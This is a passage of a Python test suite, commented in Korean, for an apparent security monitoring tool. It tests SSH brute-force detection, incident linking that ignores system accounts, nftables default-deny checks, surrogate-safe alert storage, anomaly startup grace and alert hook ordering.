                ev = parse_syslog("Dec  2 10:00:00 web01 sshd[1]: Failed password for root from 203.0.113.9 port 5000 ssh2")
                ev.ts = 1.8e9 + t
                got += ids(det.process(ev))
            self.assertEqual(got, ["auth.ssh_bruteforce"], order)


# ====================================================================== 6. 사건 묶기: 사람이 아닌 계정은 잇지 않는다
def logon(name, lt=3, ip="203.0.113.7", sid=None, host="PC1"):
    d = {"LogonType": str(lt), "TargetUserName": name, "IpAddress": ip}
    if sid:
        d["TargetUserSid"] = sid
    return Event(source="winevent", host=host, message="", raw="", src_ip=ip, user=name,
                 fields={"event_id": 4624, "data": d})


class TestIncidentNonPerson(unittest.TestCase):
    def test_non_person_logons_make_no_link(self):
        for name in ("ANONYMOUS LOGON", "anonymous logon", "NT AUTHORITY\\ANONYMOUS LOGON", "SYSTEM", "LOCAL SERVICE",
                     "NETWORK SERVICE", "DWM-1", "UMFD-0", "PC1$", "-", "", "익명 로그온"):
            self.assertIsNone(incidents.login_of(logon(name)), name)
        self.assertIsNone(incidents.login_of(logon("Anonim", sid="S-1-5-7")))        # 다른 언어의 이름: SID 로 안다
        self.assertIsNone(incidents.login_of(logon("whatever", sid="S-1-5-90-0-1")))
        self.assertEqual(incidents.login_of(logon("kim", sid="S-1-5-21-1-2-3-1104")), ("kim", "203.0.113.7", "PC1"))
        self.assertEqual(incidents.login_of(logon("systemadmin")), ("systemadmin", "203.0.113.7", "PC1"))
        ssh = Event(source="auth", host="web01", message="", raw="", src_ip="203.0.113.7", user="deploy",
                    fields={"action": "ssh_success"})
        self.assertEqual(incidents.login_of(ssh), ("deploy", "203.0.113.7", "web01"))

    def test_anonymous_logon_does_not_pull_alerts_into_an_external_incident(self):
        conn = sqlite3.connect(":memory:", check_same_thread=False)
        tr = IncidentTracker(conn, threading.RLock())
        t0 = time.time()

        def alert(rule, cat, ip=None, user=None, dt=0.0):
            return Alert(rule_id=rule, title=rule, severity=2, category=cat, mitre="", src_ip=ip, user=user, host="PC1",
                         source="winevent", ts=t0 + dt)
        tr.hook(alert("web.scan", "recon", ip="203.0.113.7"), 1)
        ev = parse_winevent({"Channel": "Security", "Id": 4624, "Provider": "Microsoft-Windows-Security-Auditing",
                             "Msg": "x", "Host": "PC1",
                             "Data": {"LogonType": "3", "TargetUserName": "ANONYMOUS LOGON",
                                      "TargetDomainName": "NT AUTHORITY", "IpAddress": "203.0.113.7"}})
        tr.on_event(ev)
        tr.on_event(logon("SYSTEM"))
        self.assertEqual(len(tr.links), 0)
        tr.hook(alert("sigma.x", "persistence", user="NT AUTHORITY\\ANONYMOUS LOGON", dt=5), 2)
        tr.hook(alert("sigma.y", "persistence", user="SYSTEM", dt=6), 3)
        rows = {r["key"]: r["alert_count"] for r in tr.list("all")}
        self.assertEqual(rows["ip:203.0.113.7"], 1)
        # 직접 넣으려 해도 기억하지 않는다. 이미 남아 있던 연결도 쓰지 않는다
        tr.note_login("203.0.113.7", "SYSTEM", "PC1", t0)
        self.assertEqual(len(tr.links), 0)
        tr.links[("system", "pc1")] = ("203.0.113.7", t0)
        tr.hook(alert("sigma.z", "persistence", user="SYSTEM", dt=7), 4)
        self.assertEqual({r["key"]: r["alert_count"] for r in tr.list("all")}["ip:203.0.113.7"], 1)
        # 사람 계정은 예전처럼 이어진다
        tr.on_event(logon("kim"))
        tr.hook(alert("sigma.k", "execution", user="CORP\\kim", dt=8), 5)
        self.assertEqual({r["key"]: r["alert_count"] for r in tr.list("all")}["ip:203.0.113.7"], 2)


# ====================================================================== 7. 방화벽 점검: 기본으로 막는 태도가 있어야 양호
NFT_HAND = '''table inet filter {
	set admins {
		type ipv4_addr
		flags interval
		elements = { 10.0.0.0/8, 192.168.10.0/24 }
	}

	chain input {
		type filter hook input priority filter; policy drop;
		ct state established,related accept
		ct state invalid drop
		iifname "lo" accept
		ip protocol icmp accept
		tcp dport 22 ip saddr @admins accept comment "ssh from \\"admin\\" nets"
		tcp dport { 80, 443 } accept
	}

	chain forward {
		type filter hook forward priority filter; policy drop;
	}

	chain output {
		type filter hook output priority filter; policy accept;
	}
}
'''
NFT_FIREWALLD = '''table inet firewalld {
	chain mangle_PREROUTING {
		type filter hook prerouting priority mangle + 10; policy accept;
		jump mangle_PREROUTING_ZONES
	}

	chain mangle_PREROUTING_ZONES {
		iifname "eth0" goto mangle_PRE_public
		goto mangle_PRE_public
	}

	chain mangle_PRE_public {
	}

	chain filter_INPUT {
		type filter hook input priority filter + 10; policy accept;
		ct state { established, related } accept
		ct status dnat accept
		iifname "lo" accept
		ct state invalid drop
		jump filter_INPUT_ZONES
		reject with icmpx admin-prohibited
	}

	chain filter_FORWARD {
		type filter hook forward priority filter + 10; policy accept;
		ct state { established, related } accept
		reject with icmpx admin-prohibited
	}

	chain filter_INPUT_ZONES {
		iifname "eth0" goto filter_IN_public
		goto filter_IN_public
	}

	chain filter_IN_public {
		jump filter_IN_public_pre
		jump filter_IN_public_log
		jump filter_IN_public_deny
		jump filter_IN_public_allow
		jump filter_IN_public_post
		meta l4proto { icmp, ipv6-icmp } accept
	}

	chain filter_IN_public_pre {
	}

	chain filter_IN_public_log {
	}

	chain filter_IN_public_deny {
	}

	chain filter_IN_public_allow {
		tcp dport 22 ct state { new, untracked } accept
		ip6 daddr fe80::/64 udp dport 546 ct state { new, untracked } accept
	}

	chain filter_IN_public_post {
	}
}
'''
# firewalld 의 trusted 영역: 영역 체인이 조건 없는 accept 로 끝난다 (전부 허용)
NFT_FIREWALLD_TRUSTED = NFT_FIREWALLD.replace("\t\tmeta l4proto { icmp, ipv6-icmp } accept\n\t}",
                                              "\t\taccept\n\t}")
NFT_UFW_ACTIVE = '''# Warning: table ip filter is managed by iptables-nft, do not touch!
table ip filter {
	chain ufw-before-logging-input {
	}

	chain ufw-before-input {
		iifname "lo" counter packets 12 bytes 900 accept
		ct state related,established counter packets 300 bytes 40000 accept
		ct state invalid counter packets 0 bytes 0 jump ufw-logging-deny
		ct state invalid counter packets 0 bytes 0 drop
		counter packets 5 bytes 300 jump ufw-not-local
	}

	chain ufw-after-input {
		udp dport 137 counter packets 0 bytes 0 jump ufw-skip-to-policy-input
	}

	chain ufw-reject-input {
	}

	chain ufw-logging-deny {
		limit rate 3/minute burst 10 packets counter packets 0 bytes 0 log prefix "[UFW BLOCK] "
	}

	chain ufw-not-local {
		fib daddr type local counter packets 5 bytes 300 return
		counter packets 0 bytes 0 drop
	}

	chain ufw-skip-to-policy-input {
		counter packets 0 bytes 0 drop
	}

	chain ufw-user-input {
		tcp dport 22 counter packets 2 bytes 120 accept
	}

	chain INPUT {
		type filter hook input priority filter; policy drop;
		counter packets 317 bytes 41200 jump ufw-before-logging-input
		counter packets 317 bytes 41200 jump ufw-before-input
		counter packets 5 bytes 300 jump ufw-after-input
		counter packets 5 bytes 300 jump ufw-reject-input
		counter packets 5 bytes 300 jump ufw-user-input
	}

	chain FORWARD {
		type filter hook forward priority filter; policy drop;
	}

	chain OUTPUT {
		type filter hook output priority filter; policy accept;
	}
}
'''
# ufw 를 끈 뒤: 체인 이름은 남아 있고(이름에 reject·deny 가 들어 있다) 정책은 accept, 체인은 비어 있다
NFT_UFW_DISABLED = '''table ip filter {
	chain ufw-reject-input {
	}

	chain ufw-logging-deny {
	}

	chain ufw-skip-to-policy-input {
	}

	chain INPUT {
		type filter hook input priority filter; policy accept;
		counter packets 5 bytes 300 jump ufw-reject-input
		counter packets 5 bytes 300 jump ufw-skip-to-policy-input
	}
}
'''
# iptables-save 식 규칙을 iptables-nft 가 nft 로 보여 주는 꼴: 끝에 조건 없는 거절 (RHEL 6 식)
NFT_IPTABLES_TAIL_REJECT = '''table ip filter {
	chain INPUT {
		type filter hook input priority filter; policy accept;
		ct state related,established counter packets 100 bytes 9000 accept
		iifname "lo" counter packets 0 bytes 0 accept
		tcp dport 22 ct state new counter packets 1 bytes 60 accept
		counter packets 7 bytes 420 reject with icmp type host-prohibited
	}
}
'''


def nft_input(body, policy="accept", extra=""):
    return ("table inet filter {\n chain input {\n  type filter hook input priority 0; policy %s;\n%s }\n%s}\n"
            % (policy, body, extra))


class TestNftDefaultDeny(unittest.TestCase):
    def ok(self, text, msg=None):
        self.assertTrue(nft_input_filtered(text), msg or text)

    def bad(self, text, msg=None):
        self.assertFalse(nft_input_filtered(text), msg or text)

    def test_real_looking_rulesets(self):
        self.ok(NFT_HAND, "손으로 쓴 규칙 (policy drop)")
        self.ok(NFT_FIREWALLD, "firewalld public 영역 (끝에 reject)")
        self.bad(NFT_FIREWALLD_TRUSTED, "firewalld trusted 영역은 전부 허용")
        self.ok(NFT_UFW_ACTIVE, "ufw 켜짐 (policy drop)")
        self.bad(NFT_UFW_DISABLED, "ufw 꺼짐: 이름에 reject 가 든 빈 체인뿐")
        self.ok(NFT_IPTABLES_TAIL_REJECT, "iptables 식: 끝에 조건 없는 reject")
        self.bad(NFT_IPTABLES_TAIL_REJECT.replace("\t\tcounter packets 7 bytes 420 reject with icmp type host-prohibited\n", ""))

    def test_block_list_only_is_not_a_firewall(self):
        self.bad('# Warning: table ip filter is managed by iptables-nft, do not touch!\ntable ip filter {\n'
                 ' chain SELS {\n  ip saddr 203.0.113.9 counter packets 0 bytes 0 drop\n'
                 '  ip saddr 198.51.100.0/24 counter packets 0 bytes 0 drop\n }\n'
                 ' chain INPUT {\n  type filter hook input priority filter; policy accept;\n'
                 '  counter packets 10 bytes 900 jump SELS\n }\n}\n', "iptables-nft 의 SELS 체인")
        self.bad(nft_input("  ip saddr 203.0.113.9 counter drop\n"), "INPUT 의 주소 하나짜리 차단")
        self.bad(nft_input("  ip saddr @blocked drop\n  tcp dport 23 reject\n  ct state invalid drop\n"),
                 "조건이 붙은 drop 은 기본 태도가 아니다")
        self.bad('table inet sels {\n chain input {\n  type filter hook input priority -10; policy drop;\n }\n}\n',
                 "SelS 자신의 테이블")

    def test_names_containing_drop_or_reject_are_not_rules(self):
        self.bad('table ip filter {\n chain INPUT {\n  type filter hook input priority 0; policy accept;\n'
                 '  counter jump log-drop\n }\n chain log-drop {\n }\n}\n')
        self.bad('table inet filter {\n set no-drop {\n  type ipv4_addr\n }\n chain input {\n'
                 '  type filter hook input priority 0; policy accept;\n  ip saddr @no-drop accept\n }\n}\n')
        self.bad('table ip filter {\n chain INPUT {\n  type filter hook input priority filter; policy accept;\n'
                 '  counter jump ufw-reject-input\n }\n chain ufw-reject-input {\n }\n}\n')
        self.bad(nft_input('  tcp dport 22 accept comment "then drop"\n  log prefix "reject " counter\n'))
        # 그런 이름의 체인이 정말로 조건 없이 버리면 양호다
        self.ok('table ip filter {\n chain INPUT {\n  type filter hook input priority 0; policy accept;\n'
                '  tcp dport 22 accept\n  counter jump log-drop\n }\n chain log-drop {\n'
                '  log prefix "DROP " level info\n  counter packets 1 bytes 60 drop\n }\n}\n')

    def test_dormant_tables_do_not_count(self):
        self.bad('table inet filter {\n flags dormant\n chain input {\n  type filter hook input priority 0; policy drop;\n }\n}\n')
        self.bad('table inet filter { flags dormant; chain input { type filter hook input priority 0; policy drop; } }\n')
        self.ok('table inet off {\n flags dormant\n chain input {\n  type filter hook input priority 0; policy accept;\n }\n}\n'
                'table inet on {\n chain input {\n  type filter hook input priority 0; policy drop;\n }\n}\n')

    def test_quotes_and_comments(self):
        self.bad(nft_input('  tcp dport 22 accept comment "say \\"never drop\\" here"\n'), "설명 글 속의 drop")
        self.ok(nft_input('  tcp dport 22 accept comment "a \\" b"\n  drop\n'), "\\\" 뒤의 진짜 drop 을 삼키면 안 된다")
        self.ok(nft_input('  tcp dport 22 accept comment "닫히지 않은 따옴표\n  drop\n'), "따옴표는 줄을 넘지 않는다")
        self.ok(nft_input("  tcp dport { 22, # ssh }\n   80 } accept\n  drop\n"), "주석 안의 중괄호")
        self.bad(nft_input("  tcp dport { 22, # do not drop\n   80 } accept\n"), "주석 안의 drop")

    def test_jumps_gotos_and_verdict_maps(self):
        # 쉼표가 붙은 대상 이름('jump ssh_in,')을 그대로 체인 이름으로 읽지 않는다
        self.assertEqual(sca._nft_rule_verdict("jump ssh_in,"), ("jump", "ssh_in"))
        self.assertEqual(sca._nft_rule_verdict("counter packets 1 bytes 2 goto deny }"), ("goto", "deny"))
        self.assertIsNone(sca._nft_rule_verdict("tcp dport vmap { 22 : jump ssh_in, 80 : jump web_in }"))
        vmap = "  ct state established,related accept\n  tcp dport vmap { 22 : jump ssh_in, 80 : jump web_in }\n"
        chains = " chain ssh_in {\n  ip saddr != 10.0.0.0/8 drop\n  accept\n }\n chain web_in {\n  accept\n }\n"
        self.ok(nft_input(vmap + "  drop\n", extra=chains), "포트별 갈림 뒤에 조건 없는 drop")
        self.ok(nft_input(vmap, policy="drop", extra=chains))
        self.bad(nft_input(vmap, extra=chains), "목록에 없는 포트는 전부 받는다")
        # jump 는 돌아오고 goto 는 돌아오지 않는다
        self.ok(nft_input("  jump allow\n  drop\n", extra=" chain allow {\n  tcp dport 22 accept\n }\n"))
        self.ok(nft_input("  goto final\n", extra=" chain final {\n  tcp dport 22 accept\n  reject with icmpx port-unreachable\n }\n"))
        self.bad(nft_input("  goto allow\n  drop\n", extra=" chain allow {\n  tcp dport 22 accept\n }\n"),
                 "goto 뒤의 drop 에는 닿지 않는다")
        self.ok(nft_input("  goto allow\n  drop\n", policy="drop", extra=" chain allow {\n  tcp dport 22 accept\n }\n"))
        self.bad(nft_input("  jump a\n", extra=" chain a {\n  jump b\n }\n chain b {\n  jump a\n }\n"), "돌고 도는 jump")

    def test_unconditional_accept_before_the_deny(self):
        self.bad(nft_input("  accept\n  drop\n"))
        self.bad(nft_input("  counter accept\n", policy="drop"), "policy drop 이어도 첫 줄이 accept 면 전부 허용")
        self.bad(nft_input("  jump all\n", policy="drop", extra=" chain all {\n  accept\n }\n"))
        self.ok(nft_input('  iifname "lo" accept\n  iifname != "lo" counter drop\n'), "루프백 말고는 전부 버림")
        self.ok(nft_input("  tcp dport 22 accept\n  log prefix \"in \" flags all counter drop\n"))
        self.bad(nft_input("  limit rate 10/second drop\n"), "속도 제한이 붙은 drop")

    def test_only_input_filter_hooks_count(self):
        self.bad('table ip filter {\n chain FORWARD {\n  type filter hook forward priority 0; policy drop;\n }\n'
                 ' chain INPUT {\n  type filter hook input priority 0; policy accept;\n }\n}\n', "Docker 만 있는 서버")
        self.bad('table ip nat {\n chain INPUT {\n  type nat hook input priority 100; policy accept;\n  drop\n }\n}\n')
        self.bad('table arp filter {\n chain INPUT {\n  type filter hook input priority 0; policy drop;\n }\n}\n')
        self.bad("")
        self.bad(nft_input("  tcp dport 22 accept\n"))
        self.ok(nft_input("  tcp dport 22 accept\n", policy="drop"))


# ====================================================================== 8. 짝 없는 서로게이트
BAD = json.loads('"\\ud800"')            # 에이전트 묶음이나 eve.json 의 "\ud800"


class TestLoneSurrogate(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp(prefix="a3sur_")
        self.addCleanup(shutil.rmtree, self.d, ignore_errors=True)

    def test_scrub(self):
        self.assertEqual(scrub_text("a" + BAD + "가"), "a?가")
        for same in ("plain", "한글 그대로 \U0001F600", "", None, 5):
            self.assertIs(scrub_text(same), same)
        self.assertEqual(scrub({"k" + BAD: ["x", (BAD, 1), {"n": BAD + "z"}], "ok": None}),
                         {"k?": ["x", ("?", 1), {"n": "?z"}], "ok": None})

    def test_alerts_with_a_surrogate_are_stored_and_later_alerts_survive(self):
        store = Storage(os.path.join(self.d, "soc.db"))
        self.addCleanup(store.db.close)
        eng = Engine({"detection": {"suppress_seconds": 300}}, store, _Null(), _Null())
        seen = []
        eng.alert_hooks.append(lambda a, i: seen.append((a.rule_id, i)))

        class Det:
            def process(self, ev):
                return [Alert(rule_id="t.bad", title="제목 " + BAD, severity=3, category="c", mitre="", src_ip=None,
                              user="kim" + BAD, host="h" + BAD, source="suricata", description="설명 " + BAD,
                              samples=["표본 " + BAD, {"nested": [BAD]}]),
                        Alert(rule_id="t.good", title="다음 경보", severity=2, category="c", mitre="", src_ip="203.0.113.5",
                              user=None, host="h", source="suricata", samples=["정상"])]
        eng.detector = Det()
        eng.ingest_event(Event(source="suricata", host="h", message="m", raw="r"))
        self.assertEqual([r for r, _ in seen], ["t.bad", "t.good"])
        rows = store.db.execute("SELECT rule_id,title,user,host,description,samples FROM alerts ORDER BY id").fetchall()
        self.assertEqual([r["rule_id"] for r in rows], ["t.bad", "t.good"])
        self.assertEqual((rows[0]["title"], rows[0]["user"], rows[0]["host"], rows[0]["description"]),
                         ("제목 ?", "kim?", "h?", "설명 ?"))
        self.assertEqual(json.loads(rows[0]["samples"]), ["표본 ?", {"nested": ["?"]}])
        # 같은 경보가 다시 나면(묶기) 그것도 실패하지 않는다
        eng.ingest_event(Event(source="suricata", host="h", message="m", raw="r"))
        self.assertEqual(store.db.execute("SELECT count FROM alerts WHERE rule_id='t.bad'").fetchone()["count"], 2)

    def test_one_failing_alert_does_not_drop_the_rest(self):
        class Store:
            def __init__(self):
                self.ok = []

            def insert_alert(self, a):
                if a.rule_id == "t.boom":
                    raise ValueError("저장 실패")
                self.ok.append(a.rule_id)
                return len(self.ok)

            def bump_alert(self, *a):
                pass
        store = Store()
        eng = Engine({}, store, _Null(), _Null())

        class Det:
            def process(self, ev):
                return [Alert(rule_id=r, title=r, severity=2, category="c", mitre="", src_ip="203.0.113.5", user=None,
                              host="h", source="x") for r in ("t.boom", "t.after")]
        eng.detector = Det()
        logging.disable(logging.CRITICAL)
        try:
            eng.ingest_event(Event(source="x", host="h", message="m", raw="r"))
        finally:
            logging.disable(logging.NOTSET)
        self.assertEqual(store.ok, ["t.after"])

    def test_event_log_keeps_rows_after_a_bad_one(self):
        el = EventLog(os.path.join(self.d, "events.db"))
        self.addCleanup(el.db.close)
        el.add(Event(source="web", host="h", message="first", raw="first"))
        el.add(Event(source="suricata", host="h" + BAD, message="msg " + BAD, raw="raw " + BAD, user="u" + BAD))
        el.add(Event(source="web", host="h", message="third", raw="third"))
        self.assertEqual(el.flush(), 3)
        rows = [r["raw"] for r in el.search(limit=10)["rows"]]
        self.assertEqual(sorted(rows), ["first", "raw ?", "third"])
        # add 를 거치지 않고 버퍼에 들어온 나쁜 줄이 있어도 나머지는 저장한다
        with el.buf_lock:
            el.buf += [(time.time(), "web", "h", None, None, "", "fourth"),
                       (time.time(), "web", "h", None, None, "", "bad " + BAD),
                       (time.time(), "web", "h", None, None, "", "sixth")]
        logging.disable(logging.CRITICAL)
        try:
            self.assertEqual(el.flush(), 3)
        finally:
            logging.disable(logging.NOTSET)
        rows = sorted(r["raw"] for r in el.search(limit=10)["rows"])
        self.assertEqual(rows, ["bad ?", "first", "fourth", "raw ?", "sixth", "third"])


# ====================================================================== 9. 이상 행위: 시작 직후 유예
class _Clock:
    def __init__(self, t):
        self.t = t

    def __call__(self):
        return self.t


class TestAnomalyStartupGrace(unittest.TestCase):
    def burst(self, lead):
        t0 = time.mktime((2026, 11, 2, 10, 0, 0, 0, 0, -1))
        base = (int(t0) // 60 + 1) * 60
        d = AnomalyDetector(sqlite3.connect(":memory:"), threading.RLock(),
                            {"anomaly": {"learning_days": 0, "save_interval": 1e9, "rate_min_events": 20,
                                         "rate_startup_grace": 300}}, clock=_Clock(base))
        d.rate["web"] = {"mean": 2.0, "var": 1.0, "n": 1000, "cur": 0, "cur_min": None, "alerted": 0}
        if lead is not None:
            d.process(Event(source="web", host="h", message="x", raw="x", ts=base - lead))
        early = []
        for k in range(200):                 # 다시 켠 직후 1분 안에 몰려드는 이벤트
            early += ids(d.process(Event(source="web", host="h", message="x", raw="x", ts=base + 5 + k * 0.25)))
        later = []
        for k in range(200):                 # 유예가 끝난 뒤의 급증은 잡는다
            later += ids(d.process(Event(source="web", host="h", message="x", raw="x", ts=base + 400 + k * 0.05)))
        return early, later

    def test_slightly_old_first_event_does_not_use_up_the_grace(self):
        for lead in (None, 1, 60, 200, 299, 299.9, 301, 2 * 86400):
            early, later = self.burst(lead)
            self.assertEqual(early, [], lead)
            self.assertIn("anomaly.rate_spike", later, lead)


# ====================================================================== 10. 경보 훅은 분석 요청보다 먼저
class TestHookBeforeAnalyzer(unittest.TestCase):
    def test_incident_is_attached_before_the_analyzer_sees_the_alert(self):
        order = []

        class Store:
            n = 0

            def insert_alert(self, a):
                self.n += 1
                return self.n

            def bump_alert(self, *a):
                order.append("bump")

        class Analyzer:
            def submit(self, alert_id, severity):
                order.append(("submit", alert_id))

        class Responder:
            def on_alert(self, a, alert_id):
                order.append(("respond", alert_id))

        class Notifier:
            def on_alert(self, alert_id, severity):
                order.append(("notify", alert_id))
        eng = Engine({}, Store(), Analyzer(), Responder(), Notifier())
        eng.alert_hooks.append(lambda a, i: order.append(("hook", i)))

        def broken(a, i):
            raise RuntimeError("훅 오류")
        eng.alert_hooks.append(broken)
        a = Alert(rule_id="r", title="t", severity=3, category="c", mitre="", src_ip="203.0.113.5", user=None, host="h",
                  source="x")
        logging.disable(logging.CRITICAL)
        try:
            self.assertEqual(eng.raise_alert(a), 1)
        finally:
            logging.disable(logging.NOTSET)
        self.assertEqual(order, [("respond", 1), ("hook", 1), ("submit", 1), ("notify", 1)])   # 훅이 실패해도 분석은 요청한다
        eng.raise_alert(a)                                  # 묶인 경보: 다시 분석하지 않는다 (예전과 같음)
        self.assertEqual(order[4:], ["bump"])

    def test_with_real_incident_tracker(self):
        conn = sqlite3.connect(":memory:", check_same_thread=False)
        seen = {}

        class Store:
            def insert_alert(self, a):
                return 1

            def bump_alert(self, *a):
                pass

        class Analyzer:
            def submit(self, alert_id, severity):
                seen["incidents"] = [r["key"] for r in tr.list("all")]
        eng = Engine({}, Store(), Analyzer(), _Null())
        tr = IncidentTracker(conn, threading.RLock(), engine=eng)
        eng.alert_hooks.append(tr.hook)
        eng.raise_alert(Alert(rule_id="r", title="t", severity=3, category="recon", mitre="", src_ip="203.0.113.5",
                              user=None, host="h", source="x"))
        self.assertEqual(seen["incidents"], ["ip:203.0.113.5"])


if __name__ == "__main__":
    unittest.main()
